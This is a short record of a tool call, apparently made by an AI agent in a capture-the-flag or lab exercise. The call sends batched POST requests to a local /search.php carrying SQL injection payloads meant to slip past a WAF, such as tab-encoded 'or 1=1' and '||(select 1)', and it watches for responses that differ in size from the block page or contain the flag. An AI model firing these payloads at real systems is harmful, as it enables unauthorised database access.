# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察响应是否偏离77字节WAF拦截基线或372字节正常基线","directly_call_identifier":"search_post_numeric_sqli_bypass","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:8080","body":"username=1 or 1=1\nusername=1%09or%091=1\nusername=admin'%09or%09'1'='1\nusername=1'||(select 1)\nusername=1 and 1=1","concurrent":5,"content-type":"application/x-www-form-urlencoded","delay-seconds":0,"exclude-size":"77-77","https":"auto","keyword":"flag","max-body-size":4096,"method":"POST","paths":"/search.php\n/search.php\n/search.php\n/search.php\n/search.php","redirect-times":3,"regexp-match":"(?i)(flag|welcome|success|dashboard|beta|admin|error|syntax|filtered)","timeout":10},"next_movements":[{"id":"search_post_waf_bypass","op":"doing"}]}
```

